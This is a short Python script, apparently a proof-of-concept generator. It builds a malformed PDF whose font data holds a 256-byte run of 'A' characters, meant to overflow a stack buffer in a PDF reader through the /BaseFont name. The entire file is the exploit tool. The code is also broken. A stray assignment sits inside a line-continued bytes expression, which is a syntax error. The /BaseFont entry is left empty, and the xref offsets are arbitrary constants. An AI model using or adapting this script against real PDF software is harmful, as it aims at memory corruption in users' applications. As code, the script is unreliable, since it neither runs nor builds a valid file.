```python
import sys

def generate_poc(output_path):
    # Define the vulnerable /BaseFont name
    base_font_name = b'A' * 256  # 256 bytes to overflow the stack buffer

    # Create the PDF structure
    pdf = b"%PDF-1.7\n" \
          b"1 0 obj\n" \
          b"<</Type/CIDFont/Subtype/CIDFontType0>>\n" \
          b"2 0 obj\n" \
          b"<</BaseFont>>\n" \
          b"3 0 obj\n" \
          b"<</Length %d>>\n" % len(base_font_name) \
          bstream = b"stream\n" + base_font_name + b"\n" \
          b"endstream\n" \
          b"endobj\n" \
          b"4 0 obj\n" \
          b"<</Length 0>>\n" \
          b"stream\n" \
          b"endstream\n" \
          b"endobj\n" \
          b"xref\n" \
          b"0 5\n" \
          b"0000000000 65535 f \n" \
          b"0000000015 00000 n \n" \
          b"0000000025 00000 n \n" \
          b"0000000035 00000 n \n" \
          b"0000000045 65535 f \n" \
          b"trailer\n" \
          b"<</Size 5/Root 1 0 R>>\n" \
          b"startxref\n" \
          b"46\n" \
          b"%%EOF\n"

    with open(output_path, 'wb') as f:
        f.write(pdf)

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("Usage: python poc_generator.py <output_path>")
        sys.exit(1)

    output_path = sys.argv[1]
    generate_poc(output_path)
```